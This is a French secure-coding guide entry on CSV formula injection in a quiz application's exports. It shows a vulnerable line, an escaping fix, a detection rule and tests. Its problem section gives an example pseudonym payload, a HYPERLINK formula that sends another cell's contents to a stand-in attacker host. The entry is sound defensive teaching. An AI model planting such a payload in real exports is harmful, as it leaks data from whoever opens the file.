# 🩹 PB-09 — Injection de formule dans un CSV

> **CWE-1236** · OWASP A03 · **Phases 0-3** · **Gravité typique :** Moyenne

## Le problème
Un export CSV (résultats, questions) contient une cellule qui commence par `=`, `+`, `-` ou `@`. À l'ouverture dans Excel, LibreOffice ou Google Sheets, elle est **exécutée comme une formule** : lien piégé (`=HYPERLINK(...)`), fuite du contenu des autres cellules vers un site externe, voire exécution de commande sur d'anciens tableurs.

Exemple : un apprenant de la phase 3 choisit le pseudo `=HYPERLINK("https://attaquant.example/?d="&A2;"Cliquez")`, puis l'admin exporte les résultats de la classe.

## Comment on le repère
- Semgrep `quizy.csv.formula-injection` (écriture CSV qui ne passe pas par `escapeCell`).
- Test d'export avec une donnée piégée.

## ❌ Code vulnérable

```js
const line = [result.pseudo, result.score, result.question].join(';');
```

## ✅ Code corrigé

```js
// src/formats/csv.js — seule fonction autorisée pour écrire une cellule
const DANGEROUS_START = /^[=+\-@\t\r]/;

export function escapeCell(value) {
  let s = value == null ? '' : String(value);
  if (DANGEROUS_START.test(s)) s = `'${s}`;              // neutralise la formule
  if (/[";\n\r]/.test(s)) s = `"${s.replace(/"/g, '""')}"`; // échappement CSV standard
  return s;
}

export const toCsvLine = (cells) => cells.map(escapeCell).join(';');
```

- Les nombres légitimement négatifs (`-5`) prennent aussi l'apostrophe : acceptable, le tableur les affiche comme texte. Les colonnes numériques produites par l'application (score, temps) ne sont jamais négatives.
- **Lecture** d'un CSV importé : l'apostrophe initiale ajoutée par un export est retirée avant validation, pour qu'un fichier exporté se réimporte à l'identique.

## Comment le tester

```js
it.each(['=1+1', '+1', '-1', '@SUM(A1)', '\t=1'])('neutralise %s', (v) => {
  expect(escapeCell(v).replace(/^"|"$/g, '')).toMatch(/^'/);
});

it('reste réimportable', () => {
  const csv = toCsvLine(['=HYPERLINK("x")', 'B']);
  expect(parseCsvLine(csv)).toEqual(['=HYPERLINK("x")', 'B']);
});
```

## Référence
OWASP : *CSV Injection*.
